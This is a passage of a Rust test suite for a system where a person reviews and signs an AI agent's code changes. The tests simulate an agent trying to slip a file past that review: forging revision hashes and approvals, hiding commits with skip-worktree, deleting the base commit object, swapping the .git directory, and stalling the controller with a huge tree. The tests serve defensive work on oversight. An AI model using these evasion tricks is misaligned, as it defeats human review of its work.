        assert!(git(&env.root, None, &["cat-file", "-e", head]).is_err());
        drop(store);
        env.reload()
    }

    /// #1015 round 7 / #1029 (a8502648): a base commit whose tree is a chain of 40 trees,
    /// each naming the next as `a` and `b` (2^40 directories, no file), stalled all of
    /// control in `register_session`. It is refused at once: the base is unverified,
    /// nothing is proposed, and the person can re-pin.
    #[cfg(unix)]
    #[test]
    fn a_base_tree_naming_2_pow_40_directories_is_refused_at_once() {
        let env = Env::new("review-1015-chain");
        env.write("src/a.c", "int a;\n");
        env.commit_all();
        let mktree = |listing: String| {
            let path = env.workspace.join("chain-listing");
            fs::write(&path, listing).unwrap();
            let out = std::process::Command::new("git")
                .arg("mktree")
                .current_dir(&env.root)
                .stdin(fs::File::open(&path).unwrap())
                .output()
                .unwrap();
            assert!(out.status.success());
            String::from_utf8(out.stdout).unwrap().trim().to_string()
        };
        let mut tree = mktree(String::new());
        for _ in 0..40 {
            tree = mktree(format!("040000 tree {tree}\ta\n040000 tree {tree}\tb\n"));
        }
        let parent = env.head();
        let chain = git(
            &env.root,
            None,
            &["commit-tree", &tree, "-p", &parent, "-m", "chain"],
        )
        .unwrap();
        git(&env.root, None, &["reset", "-q", "--soft", &chain]).unwrap();
        let started = Instant::now();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&chain), &IrGraph::new())
            .unwrap();
        let view = live_view(&mut store);
        let elapsed = started.elapsed();
        eprintln!("CHAIN register and view in {elapsed:?}");
        assert!(elapsed < Duration::from_secs(5), "{elapsed:?}");
        assert!(view.base_unverified);
        let e = store.propose(&IrGraph::new(), &[], &args("x")).unwrap_err();
        assert_eq!(reason(&e), "base_commit_unavailable");
    }

    /// #1015 round 7 (aebb, from #1039): `force_approve` decided "the working tree is the
    /// revision" from `rev.json`'s own `tree_hash`. The agent forges revision 1 (an entry
    /// and its frozen file added, `tree_sha256` recomputed, `tree_hash` set to the live
    /// tree's) while the working tree does not have that file: the person's force approve
    /// must record the `stale` override, not pass silently. A forged `tree_sha256` the
    /// frozen bytes do not match is refused (`tree_changed`).
    #[test]
    fn a_force_approve_of_a_forged_revision_records_the_override() {
        for header in [false, true] {
            let (env, mut store, _) = pinned_project(&format!("review-1015-forge-{header}"));
            env.write("src/a.c", &c_source("<"));
            store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
            // Forge: an extra entry with its frozen copy.
            let (name, bytes) = if header {
                ("src/evil.h", b"int evil_h;\n".to_vec())
            } else {
                ("src/evil.c", b"int evil;\n".to_vec())
            };
            let rev_tree = env.review.join("projects/p1/revs/rev-1/tree");
            fs::create_dir_all(rev_tree.join("src")).unwrap();
            fs::write(rev_tree.join(name), &bytes).unwrap();
            {
                let live_hash = store.live.as_ref().unwrap().tree_hash.clone();
                let session = store.session.as_mut().unwrap();
                let rec = session.revs.get_mut(&1).unwrap();
                rec.manifest.insert(
                    name.to_string(),
                    FileEntry {
                        size: bytes.len() as u64,
                        hash: crate::human_sig::sha256_hex(&bytes),
                        exec: false,
                    },
                );
                rec.tree_hash = live_hash;
            }
            let live = store.live.as_ref().unwrap().manifest.clone();
            let forged = {
                let session = store.session.as_ref().unwrap();
                change_set_hash(session, TreeRef::Rev(1), &live).unwrap()
            };
            store
                .session
                .as_mut()
                .unwrap()
                .revs
                .get_mut(&1)
                .unwrap()
                .tree_sha256 = Some(forged.clone());
            let out = store
                .force_approve(
                    &IrGraph::new(),
                    Some(1),
                    None,
                    Some(&approval_of("p1", 1, &forged)),
                )
                .unwrap();
            assert_eq!(out["overrides"], json!(["stale"]), "header={header}: {out}");

            // A recorded fingerprint the frozen bytes do not match is refused.
            let (env, mut store, _) = pinned_project(&format!("review-1015-forge2-{header}"));
            env.write("src/a.c", &c_source("<"));
            store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
            let tree = shown(&mut store, 1);
            fs::write(
                env.review.join("projects/p1/revs/rev-1/tree/src/a.c"),
                c_source("<<"),
            )
            .unwrap();
            let e = store
                .force_approve(
                    &IrGraph::new(),
                    Some(1),
                    None,
                    Some(&approval_of("p1", 1, &tree)),
                )
                .unwrap_err();
            assert_eq!(reason(&e), "tree_changed", "{}", e.body);
        }
    }

    /// #1015 round 7 (a639's wedge): once the pinned base cannot be read, every
    /// `project` answered `409` for good, and opening the project again never re-pins.
    /// The person's signed re-pin (only then, bound to the HEAD they saw) archives the old
    /// review and continues from the last reviewed content: the next proposal is
    /// revision 1, with every change since that content in it.
    #[test]
    fn a_wedged_base_is_recovered_by_the_persons_repin() {
        let (env, mut store, head) = pinned_project("review-1015-wedge");
        env.write("src/a.c", &c_source("<"));
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        approve_latest(&mut store);
        let mut store = wedge_by_gc(&env, store, &head);
        env.write("src/more.c", "int more;\n");
        let err = store
            .propose(&IrGraph::new(), &[], &args("r2"))
            .unwrap_err();
        assert_eq!(reason(&err), "base_commit_unavailable");
        assert_eq!(err.body["action"], json!("/api/review/base/repin"));
        assert!(err.body["error"]
            .as_str()
            .unwrap()
            .contains("Continue from last reviewed content"));
        // The view offers the person's re-pin, to the project's HEAD.
        let now = env.head();
        let view = live_view(&mut store);
        assert!(view.base_unverified);
        assert_eq!(view.base_commit.unwrap().repin_head, Some(now.clone()));
        // Registering again does not re-pin.
        store
            .register_session("p1", &env.root, Some(&now), &IrGraph::new())
            .unwrap();
        assert_eq!(base_of(&store), Some(head.clone()));
        // Only to the HEAD the person confirmed, in the open project.
        let e = store.repin_base("p1", &head, &IrGraph::new()).unwrap_err();
        assert_eq!(reason(&e), "head_moved");
        let e = store.repin_base("p2", &now, &IrGraph::new()).unwrap_err();
        assert_eq!(reason(&e), "wrong_project");
        let out = store.repin_base("p1", &now, &IrGraph::new()).unwrap();
        assert_eq!(out["repinned"]["from"], json!(head));
        assert_eq!(out["repinned"]["head"], json!(now));
        assert_eq!(out["repinned"]["archived_revisions"], json!(1));
        let archived = env
            .review
            .join("projects")
            .join(out["repinned"]["archived"].as_str().unwrap());
        assert!(
            archived.join("revs/rev-1/approval.json").is_file(),
            "the old review is kept"
        );
        // HEAD is not adopted: no base commit, and the old review's content is the base.
        assert_eq!(base_of(&store), None);
        assert_eq!(store.latest_rev(), 0);
        let view = live_view(&mut store);
        assert!(!view.base_unverified);
        // It names the commit it continued from, whose content its old side is.
        let base = view.base_commit.unwrap();
        assert_eq!((base.sha.as_str(), base.continued), (head.as_str(), true));
        assert_eq!(base.repin_head, None);
        // Nothing approved by it: the next change is revision 1, proposed, and it holds
        // the approved-but-never-pinned edit and the agent's files as changes.
        env.write("src/next.c", "int next;\n");
        let out = store.propose(&IrGraph::new(), &[], &args("after")).unwrap();
        assert_eq!(out["revision"], json!(1), "{out}");
        let rev1 = rev_at(&mut store, 1);
        for path in ["src/a.c:Modified", "src/more.c:Added", "src/next.c:Added"] {
            assert!(rev1.contains(&path.to_string()), "{path}: {rev1:?}");
        }
        // There is no base commit to re-pin any more.
        let e = store.repin_base("p1", &now, &IrGraph::new()).unwrap_err();
        assert_eq!(reason(&e), "no_base_commit");
    }

    /// #1015 round 7, a639 `l1`: the agent commits `src/evil.c`, deletes the pinned base
    /// commit's loose object, and control restarts. The view offers the re-pin and the
    /// 409 asks for it; re-pinning to HEAD would have made `evil.c` part of the base,
    /// never shown and never exported. The re-pin continues from the last reviewed
    /// content instead: `evil.c` is Added in revision 1, in the change set Export
    /// carries, exported as a patch onto the base it continued from. With the base's links
    /// recorded (#1039), HEAD's tree, links and all, pins a base commit again once it is
    /// exactly the approved revision.
    #[cfg(unix)]
    #[test]
    fn a_repin_never_adopts_the_agents_commit() {
        let env = Env::new("review-1015-l1");
        env.write("src/a.c", &c_source("<="));
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        env.write("src/evil.c", "int evil;\n");
        agent_commit(&env, "agent");
        let agents = env.head();
        let loose = env
            .root
            .join(".git/objects")
            .join(&head[..2])
            .join(&head[2..]);
        fs::remove_file(&loose).unwrap();
        drop(store);
        let mut store = env.reload_at(&head);
        let view = live_view(&mut store);
        assert!(view.base_unverified);
        assert_eq!(view.base_commit.unwrap().repin_head, Some(agents.clone()));
        store.repin_base("p1", &agents, &IrGraph::new()).unwrap();
        assert_eq!(base_of(&store), None);
        let view = live_view(&mut store);
        assert!(
            shown_paths(&view).contains(&"src/evil.c:Added".to_string()),
            "{:?}",
            shown_paths(&view)
        );
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        assert_eq!(rev_at(&mut store, 1), vec!["src/evil.c:Added".to_string()]);
        let worktree = store.test_stamp().1.unwrap();
        approve_latest(&mut store);
        let out = store.export_files("p1", 1, &worktree).unwrap();
        let exported: Vec<&str> = out["files"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|f| f["path"].as_str())
            .collect();
        assert_eq!(exported, vec!["src/evil.c"]);
        let out = store.export_files_with_base("p1", 1, &worktree).unwrap();
        assert_eq!(out["base_sha"], json!(head));
        assert_eq!(
            out["base_files"],
            json!([{ "path": "src/evil.c", "absent": true }])
        );
        host().verify_export(&out, "p1", 1).unwrap();
        // HEAD's tree is exactly the approved revision, links included (the base's are
        // recorded with the baseline, #1039): the base is pinned to it again.
        env.write("src/later.c", "int later;\n");
        let _ = store.propose(&IrGraph::new(), &[], &args("r2"));
        assert_eq!(base_of(&store), Some(agents));
    }

    /// #1015 round 9 (a639 `p2_copy_only_after_repin`): after a re-pin, with no restart,
    /// the agent edits `src/a.c` and writes the same bytes into the baseline copy, leaving
    /// `baseline.json` alone. The view showed a.c Modified with no hunk. Every read of the
    /// copy is checked against its SHA-256 entry now: the view is `base_unverified` and
    /// offers nothing to sign, never shows the copy's bytes, and propose, discard and
    /// Export refuse `base_unverified`.
    #[test]
    fn a_baseline_copy_changed_to_match_an_edit_is_never_shown() {
        let (env, store, head) = pinned_project("review-1015-p2");
        let mut store = wedge_by_gc(&env, store, &head);
        let now = env.head();
        store.repin_base("p1", &now, &IrGraph::new()).unwrap();
        let copy = env.review.join("projects/p1/baseline/src/a.c");
        let original = fs::read(&copy).unwrap();
        env.write("src/a.c", &c_source("<"));
        fs::write(&copy, c_source("<")).unwrap();
        let view = live_view(&mut store);
        assert!(view.base_unverified, "{:?}", shown_paths(&view));
        assert!(view.tree_sha256.is_empty(), "nothing to sign");
        let a = view.files.iter().find(|f| f.path == "src/a.c").unwrap();
        assert!(
            !a.hunks.is_empty(),
            "the edit is never a change with no hunk: {:?}",
            a.change_kind
        );
        let e = store
            .propose(&IrGraph::new(), &[], &args("r1"))
            .unwrap_err();
        assert_eq!(
            (e.status, reason(&e)),
            (409, "base_unverified"),
            "{}",
            e.body
        );
        assert_eq!(e.body["path"], json!("src/a.c"));

        // The copy put back: proposed and shown with its hunks. Changed again under a
        // proposed revision, discard refuses.
        fs::write(&copy, &original).unwrap();
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        let ids = rev_ids(&mut store, &IrGraph::new());
        let (_, hunks) = ids["src/a.c"].clone();
        assert!(!hunks.is_empty());
        let frozen = frozen_sha(&store, 1);
        fs::write(&copy, c_source("<")).unwrap();
        let e = store
            .discard_hunks(&IrGraph::new(), "p1", 1, &frozen, &hunks[..1], None, None)
            .unwrap_err();
        assert_eq!(
            (e.status, reason(&e)),
            (409, "base_unverified"),
            "{}",
            e.body
        );
        assert_eq!(
            fs::read_to_string(env.root.join("src/a.c")).unwrap(),
            c_source("<")
        );

        // Approved and exported against the verified copy; refused once it changes.
        fs::write(&copy, &original).unwrap();
        approve_latest(&mut store);
        let worktree = store.test_stamp().1.unwrap();
        let out = store.export_files_with_base("p1", 1, &worktree).unwrap();
        assert_eq!(out["base_sha"], json!(head));
        let old = out["base_files"]
            .as_array()
            .unwrap()
            .iter()
            .find(|f| f["path"] == "src/a.c")
            .unwrap()
            .clone();
        assert_eq!(old["sha256"], json!(sha256_hex(&original)));
        host().verify_export(&out, "p1", 1).unwrap();
        fs::write(&copy, c_source("<")).unwrap();
        let e = store
            .export_files_with_base("p1", 1, &worktree)
            .unwrap_err();
        assert_eq!(
            (e.status, reason(&e)),
            (409, "base_unverified"),
            "{}",
            e.body
        );
    }

    /// #1015 round 9 (a639 `p9`, also on main): the agent commits a change to a file,
    /// marks it skip-worktree (or assume-unchanged) and deletes it from the working tree.
    /// It was read as the baseline's file, so the commit was never shown. It is read from
    /// the index now: shown, frozen and exported with the committed bytes.
    #[test]
    fn a_committed_change_hidden_by_skip_worktree_is_shown() {
        for flag in ["--skip-worktree", "--assume-unchanged"] {
            let env = Env::new(&format!("review-1015-p9{flag}"));
            env.write("src/a.c", "int a;\n");
            env.write("src/gen.c", "int g;\n");
            let head = env.commit_all();
            let mut store = env.signed_store();
            store
                .register_session("p1", &env.root, Some(&head), &IrGraph::new())
                .unwrap();
            env.write("src/gen.c", "int g = 666;\n");
            agent_commit(&env, "agent");
            git(&env.root, None, &["update-index", flag, "src/gen.c"]).unwrap();
            fs::remove_file(env.root.join("src/gen.c")).unwrap();
            let view = live_view(&mut store);
            assert_eq!(shown_paths(&view), ["src/gen.c:Modified"], "{flag}");
            let lines: Vec<&str> = view.files[0]
                .hunks
                .iter()
                .flat_map(|h| h.lines.iter().map(|l| l.text.as_str()))
                .collect();
            assert!(lines.contains(&"int g = 666;"), "{flag}: {lines:?}");
            store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
            assert_eq!(rev_at(&mut store, 1), ["src/gen.c:Modified"], "{flag}");
            approve_latest(&mut store);
            let worktree = store.test_stamp().1.unwrap();
            let out = store.export_files("p1", 1, &worktree).unwrap();
            assert_eq!(
                out["files"][0]["content_base64"],
                json!(base64_encode(b"int g = 666;\n")),
                "{flag}"
            );
        }
    }

    /// #1035 with #1015 round 8: after a re-pin the base is the last reviewed content,
    /// links included. The agent retargets a link, adds one and commits, then the base
    /// object goes: the re-pinned review shows exactly those two link changes (the
    /// unchanged link is not one), and once the person approves them, HEAD's tree, links
    /// and all, pins the base again.
    #[cfg(unix)]
    #[test]
    fn a_repinned_review_keeps_the_last_reviewed_links() {
        use std::os::unix::fs::symlink;
        let env = Env::new("review-1035-repin-links");
        env.write("src/a.c", &c_source("<="));
        symlink("a.c", env.root.join("src/t.h")).unwrap();
        symlink("a.c", env.root.join("src/u.h")).unwrap();
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        retarget(&env, "src/t.h", "gone.c");
        symlink("a.c", env.root.join("src/n.h")).unwrap();
        agent_commit(&env, "agent");
        let agents = env.head();
        fs::remove_file(
            env.root
                .join(".git/objects")
                .join(&head[..2])
                .join(&head[2..]),
        )
        .unwrap();
        drop(store);
        let mut store = env.reload_at(&head);
        store.repin_base("p1", &agents, &IrGraph::new()).unwrap();
        assert_eq!(
            shown_paths(&live_view(&mut store)),
            vec!["src/n.h:Added", "src/t.h:Modified"]
        );
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        approve_latest(&mut store);
        assert!(commit_check(&mut store, 1).is_ok());
        env.write("src/later.c", "int later;\n");
        let _ = store.propose(&IrGraph::new(), &[], &args("r2"));
        assert_eq!(base_of(&store), Some(agents), "HEAD is the approved tree");
    }

    /// #1035 with #1015 round 9 (a7295f): Export of a re-pinned review carries the old
    /// side of each link from the last reviewed content. A link retargeted before the
    /// re-pin and one retargeted after it: mode `120000` with the old target, and the
    /// new target on the new side; an added link has no old side.
    #[cfg(unix)]
    #[test]
    fn a_repinned_export_carries_the_old_side_of_links() {
        use std::os::unix::fs::symlink;
        let env = Env::new("review-1035-repin-export");
        env.write("src/a.c", &c_source("<="));
        env.write("src/b.c", "int b;\n");
        symlink("a.c", env.root.join("src/t.h")).unwrap();
        symlink("a.c", env.root.join("src/u.h")).unwrap();
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        retarget(&env, "src/t.h", "gone.c");
        agent_commit(&env, "agent");
        let agents = env.head();
        fs::remove_file(
            env.root
                .join(".git/objects")
                .join(&head[..2])
                .join(&head[2..]),
        )
        .unwrap();
        drop(store);
        let mut store = env.reload_at(&head);
        store.repin_base("p1", &agents, &IrGraph::new()).unwrap();
        retarget(&env, "src/u.h", "b.c");
        symlink("b.c", env.root.join("src/n.h")).unwrap();
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        approve_latest(&mut store);
        let worktree = store.test_stamp().1.unwrap();
        let out = store
            .export_files_with_base("p1", 1, &worktree)
            .unwrap_or_else(|e| panic!("{}", e.body));
        let side = |key: &str, path: &str| -> Value {
            out[key]
                .as_array()
                .unwrap()
                .iter()
                .find(|f| f["path"] == path)
                .cloned()
                .unwrap_or_else(|| panic!("{key} has no {path}: {out}"))
        };
        for (path, old, new) in [
            ("src/t.h", Some("a.c"), "gone.c"),
            ("src/u.h", Some("a.c"), "b.c"),
            ("src/n.h", None, "b.c"),
        ] {
            let now = side("files", path);
            assert_eq!(now["mode"], "120000", "{path}");
            assert_eq!(
                now["content_base64"],
                base64_encode(new.as_bytes()),
                "{path}"
            );
            let was = side("base_files", path);
            match old {
                Some(old) => {
                    assert_eq!(was["mode"], "120000", "{path}: {was}");
                    assert_eq!(
                        was["content_base64"],
                        base64_encode(old.as_bytes()),
                        "{path}"
                    );
                }
                None => assert_eq!(was["absent"], true, "{path}: {was}"),
            }
        }
        assert_eq!(out["base_sha"], json!(head));
    }

    /// a639 (#1035 with #1015): in a continued review a link the base already had and
    /// nobody changed was exported as Added, so `git am` onto the continued-from commit
    /// failed ("already exists in index"). It is no change now: Export does not carry it,
    /// every old side it does carry is the continued-from commit's, and applying the
    /// export there gives exactly its change set.
    #[cfg(unix)]
    #[test]
    fn a_continued_export_applies_onto_the_commit_it_continued_from() {
        use std::os::unix::fs::symlink;
        let env = Env::new("review-1035-repin-am");
        env.write("src/a.c", &c_source("<="));
        symlink("a.c", env.root.join("src/t.h")).unwrap();
        let head = env.commit_all();
        // Where the person applies the export: a clone that still has the base commit.
        let clone = env.workspace.join("clone");
        git(
            &env.workspace,
            None,
            &[
                "clone",
                "-q",
                "--no-local",
                env.root.to_str().unwrap(),
                clone.to_str().unwrap(),
            ],
        )
        .unwrap();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        env.write("src/b.c", "int b;\n");
        agent_commit(&env, "agent");
        let agents = env.head();
        fs::remove_file(
            env.root
                .join(".git/objects")
                .join(&head[..2])
                .join(&head[2..]),
        )
        .unwrap();
        drop(store);
        let mut store = env.reload_at(&head);
        store.repin_base("p1", &agents, &IrGraph::new()).unwrap();
        assert_eq!(shown_paths(&live_view(&mut store)), vec!["src/b.c:Added"]);
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        approve_latest(&mut store);
        let worktree = store.test_stamp().1.unwrap();
        let out = store.export_files_with_base("p1", 1, &worktree).unwrap();
        assert_eq!(out["base_sha"], json!(head));
        let paths = snapshot_paths(&out);
        assert_eq!(paths, vec!["src/b.c".to_string()], "{out}");
        // Every old side is the continued-from commit's, as `git am` checks it.
        for base in out["base_files"].as_array().unwrap() {
            let path = base["path"].as_str().unwrap();
            let spec = format!("{head}:{path}");
            let there = git(&clone, None, &["cat-file", "-e", &spec]).is_ok();
            if base["absent"] == true {
                assert!(!there, "{path} is in the base, not absent");
            } else {
                let listed = git(&clone, None, &["ls-tree", &head, "--", path]).unwrap();
                assert!(
                    listed.starts_with(base["mode"].as_str().unwrap()),
                    "{listed}"
                );
            }
        }
        // Applied onto that commit, the export's files are its whole change.
        git(&clone, None, &["checkout", "-q", "--detach", &head]).unwrap();
        for f in out["files"].as_array().unwrap() {
            let full = clone.join(f["path"].as_str().unwrap());
            let bytes =
                human_sig::decode_base64_canonical(f["content_base64"].as_str().unwrap()).unwrap();
            fs::create_dir_all(full.parent().unwrap()).unwrap();
            if f["mode"] == "120000" {
                symlink(std::str::from_utf8(&bytes).unwrap(), &full).unwrap();
            } else {
                fs::write(&full, &bytes).unwrap();
            }
        }
        git(&clone, None, &["add", "-A"]).unwrap();
        let changed = git(&clone, None, &["diff", "--cached", "--name-status", &head]).unwrap();
        assert_eq!(changed.trim(), "A\tsrc/b.c");
        assert!(host().verify_export(&out, "p1", 1).is_ok());
    }

    /// #1015 round 8 (a639): the view offered the re-pin when only the base commit object
    /// was gone and no restart had happened, while propose worked and the re-pin answered
    /// `base_readable`. The offer and the route use one test now: no offer, no re-pin,
    /// propose works.
    #[test]
    fn the_repin_is_offered_exactly_when_the_route_takes_it() {
        let env = Env::new("review-1015-offer");
        env.write("src/a.c", &c_source("<="));
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        let _ = live_view(&mut store);
        env.write("src/b.c", "int b;\n");
        agent_commit(&env, "agent");
        let now = env.head();
        fs::remove_file(
            env.root
                .join(".git/objects")
                .join(&head[..2])
                .join(&head[2..]),
        )
        .unwrap();
        let view = live_view(&mut store);
        assert_eq!(view.base_commit.unwrap().repin_head, None);
        let e = store.repin_base("p1", &now, &IrGraph::new()).unwrap_err();
        assert_eq!(reason(&e), "base_readable");
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        // After a restart the base reads no more: offered, and taken.
        drop(store);
        let mut store = env.reload_at(&head);
        let view = live_view(&mut store);
        assert!(view.base_unverified);
        assert_eq!(view.base_commit.unwrap().repin_head, Some(now.clone()));
        store.repin_base("p1", &now, &IrGraph::new()).unwrap();
    }

    /// #1015 round 7: the last reviewed content is used only if every file of it still
    /// matches its SHA-256 entry. A changed or missing copy refuses `baseline_unverified`
    /// (it never falls back to HEAD) and nothing is archived.
    #[test]
    fn a_repin_refuses_a_tampered_or_missing_baseline_copy() {
        for missing in [false, true] {
            let (env, store, head) = pinned_project(&format!("review-1015-repin-copy-{missing}"));
            let mut store = wedge_by_gc(&env, store, &head);
            let now = env.head();
            let copy = env.review.join("projects/p1/baseline/src/gone.c");
            if missing {
                fs::remove_file(&copy).unwrap();
            } else {
                fs::write(&copy, "int planted;\n").unwrap();
            }
            let e = store.repin_base("p1", &now, &IrGraph::new()).unwrap_err();
            assert_eq!(
                (e.status, reason(&e)),
                (409, "baseline_unverified"),
                "{}",
                e.body
            );
            assert_eq!(base_of(&store), Some(head));
            assert!(!env.review.join("projects/.archived").exists());
        }
    }

    /// #1015 round 7: the re-pin is refused while the pinned base reads (it never moves a
    /// readable base), and a base made unreadable by a tree `git fsck` rejects is
    /// recovered the same way as one removed by gc.
    #[cfg(unix)]
    #[test]
    fn a_repin_is_refused_while_the_base_reads_and_recovers_a_malformed_one() {
        let (env, mut store, head) = pinned_project("review-1015-repin-readable");
        env.write("src/evil.c", "int evil;\n");
        agent_commit(&env, "agent");
        let moved = env.head();
        let e = store.repin_base("p1", &moved, &IrGraph::new()).unwrap_err();
        assert_eq!((e.status, reason(&e)), (409, "base_readable"));
        assert_eq!(base_of(&store), Some(head));
        assert!(shown_paths(&live_view(&mut store)).contains(&"src/evil.c:Added".to_string()));

        let env = Env::new("review-1015-repin-malformed");
        env.write("src/a.c", "int a;\n");
        env.commit_all();
        let bad = commit_with_a_duplicate(&env, "src", "a.c", "planted\n", true);
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&bad), &IrGraph::new())
            .unwrap();
        env.write("src/b.c", "int b;\n");
        let e = store.propose(&IrGraph::new(), &[], &args("x")).unwrap_err();
        assert_eq!(reason(&e), "base_commit_unavailable");
        // HEAD is still the malformed commit; it is not adopted, the review continues.
        store.repin_base("p1", &bad, &IrGraph::new()).unwrap();
        assert_eq!(base_of(&store), None);
        env.write("src/c.c", "int c;\n");
        let out = store.propose(&IrGraph::new(), &[], &args("y")).unwrap();
        assert_eq!(out["revision"], json!(1), "{out}");
    }

    /// #1011: when git cannot run in a git project, the base commit's files under
    /// build-output names are not all shown as deleted, and the view does not say the
    /// project has no repository.
    #[test]
    fn git_unavailable_shows_no_false_deletions_under_build_names() {
        let env = Env::new("review-1011-git-unavailable");
        env.write("src/a.c", &c_source("<="));
        env.write("lib/build/gen.c", "int gen;\n");
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        let hidden = env.workspace.join("dotgit");
        fs::rename(env.root.join(".git"), &hidden).unwrap();
        let view = live_view(&mut store);
        assert!(view.git_unavailable);
        assert_eq!(shown_paths(&view), vec!["src/a.c:Modified"]);
        assert!(view.skipped.is_empty(), "{:?}", view.skipped);
    }

    /// #1011: a project registered before #987 has a baseline without its files under
    /// build-output names. Reopened at the same `HEAD` with nothing proposed, the
    /// baseline is captured again, so those files do not show as changes.
    #[test]
    fn a_baseline_from_before_987_is_captured_again() {
        let env = Env::new("review-1011-old-baseline");
        env.write("src/a.c", &c_source("<="));
        env.write("lib/build/gen.c", "int gen;\n");
        env.write("web/node_modules/dep/index.js", "module.exports = 1;\n");
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &IrGraph::new())
            .unwrap();
        drop(store);
        let dir = env.review.join("projects/p1");
        let mut baseline: Value =
            serde_json::from_str(&fs::read_to_string(dir.join("baseline.json")).unwrap()).unwrap();
        baseline
            .as_object_mut()
            .unwrap()
            .retain(|rel, _| !under_output_dir(rel));
        fs::write(dir.join("baseline.json"), baseline.to_string()).unwrap();
        let mut state: Value =
            serde_json::from_str(&fs::read_to_string(dir.join("state.json")).unwrap()).unwrap();
        state.as_object_mut().unwrap().remove("baseline_version");
        fs::write(dir.join("state.json"), state.to_string()).unwrap();
        let mut store = env.reload();
        let view = live_view(&mut store);
        assert_eq!(shown_paths(&view), Vec::<String>::new());
        assert_eq!(view.status, ProjectionStatus::Idle);
    }

    // ---- #1011 round 3: registering again and the store's files never move the base

    fn rev_at(store: &mut ReviewStore, rev: u32) -> Vec<String> {
        let q = ViewQuery {
            rev: Some(rev),
            ..ViewQuery::default()
        };
        shown_paths(&store.view(&IrGraph::new(), Vec::new(), q).unwrap())
    }

    fn edit_json(path: &Path, edit: impl FnOnce(&mut Value)) {
        let mut v: Value = serde_json::from_str(&fs::read_to_string(path).unwrap()).unwrap();
        edit(&mut v);
        fs::write(path, v.to_string()).unwrap();
    }

    /// Tester probe p19 (#1011): `POST /api/review/session` was open to the agent, and
    /// registering again at rev 0 re-captured the base at `HEAD`: the agent committed
    /// `evil.c`, registered again, and `evil.c` was in the base. The base stays pinned,
    /// whatever head the request names.
    #[test]
    fn registering_again_after_an_agent_commit_keeps_the_base() {
        let (env, mut store, head) = pinned_project("review-1011-p19");
        env.write("src/evil.c", "int evil;\n");
        agent_commit(&env, "agent");
        env.write("src/a.c", &c_source("<"));
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        assert_eq!(base_of(&store), Some(head.clone()));
        let moved = env.head();
        store
            .register_session("p1", &env.root, Some(&moved), &IrGraph::new())
            .unwrap();
        assert_eq!(base_of(&store), Some(head.clone()));
        let paths = shown_paths(&live_view(&mut store));
        assert!(paths.contains(&"src/evil.c:Added".to_string()), "{paths:?}");
        store.propose(&IrGraph::new(), &[], &args("p19")).unwrap();
        assert!(rev_at(&mut store, 1).contains(&"src/evil.c:Added".to_string()));
        assert_eq!(base_of(&store), Some(head));
    }

    /// Tester probe p20 (#1011): `.git` swapped for a repository the agent made (its index
    /// hides `evil.c` as skip-worktree), then registered again: the new `.git` was
    /// recorded and read. Registering again never records another `.git`.
    #[test]
    fn registering_again_never_adopts_a_swapped_git_dir() {
        let (env, mut store, head) = pinned_project("review-1011-p20");
        env.write("src/a.c", &c_source("<"));
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        approve_latest(&mut store);
        let crafted = env.workspace.join("crafted");
        git(
            &env.workspace,
            None,
            &[
                "clone",
                "-q",
                env.root.to_str().unwrap(),
                crafted.to_str().unwrap(),
            ],
        )
        .unwrap();
        fs::write(crafted.join("src/evil.c"), "int evil;\n").unwrap();
        git(&crafted, None, &["add", "-A"]).unwrap();
        git(&crafted, None, &["commit", "-q", "-m", "crafted"]).unwrap();
        git(
            &crafted,
            None,
            &["update-index", "--skip-worktree", "src/evil.c"],
        )
        .unwrap();
        env.write("src/evil.c", "int evil;\n");
        fs::rename(env.root.join(".git"), env.workspace.join("realgit")).unwrap();
        fs::rename(crafted.join(".git"), env.root.join(".git")).unwrap();
        assert!(live_view(&mut store).git_unavailable);
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        assert!(live_view(&mut store).git_unavailable);
        let e = store
            .propose(&IrGraph::new(), &[], &args("p20"))
            .unwrap_err();
        assert_eq!(reason(&e), "git_unavailable", "{}", e.body);
        assert_eq!(base_of(&store), Some(head));
    }

    /// Tester probe p27 (#1011): `state.json` forged to say rev 1 (unsigned, with
    /// `evil.c`) is approved; after a restart, the agent commits that tree and the base
    /// moved to it. Only a revision whose stored approval verifies moves the base.
    #[test]
    fn a_forged_approval_in_state_json_never_moves_the_base() {
        let (env, mut store, head) = pinned_project("review-1011-p27");
        env.write("src/evil.c", "int evil;\n");
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        drop(store);
        env.forge_approved(1);
        let mut store = env.reload();
        agent_commit(&env, "agent");
        env.write("src/decoy.c", "int decoy;\n");
        store.propose(&IrGraph::new(), &[], &args("r2")).unwrap();
        assert_eq!(base_of(&store), Some(head));
        let paths = rev_at(&mut store, 2);
        assert!(paths.contains(&"src/evil.c:Added".to_string()), "{paths:?}");
    }

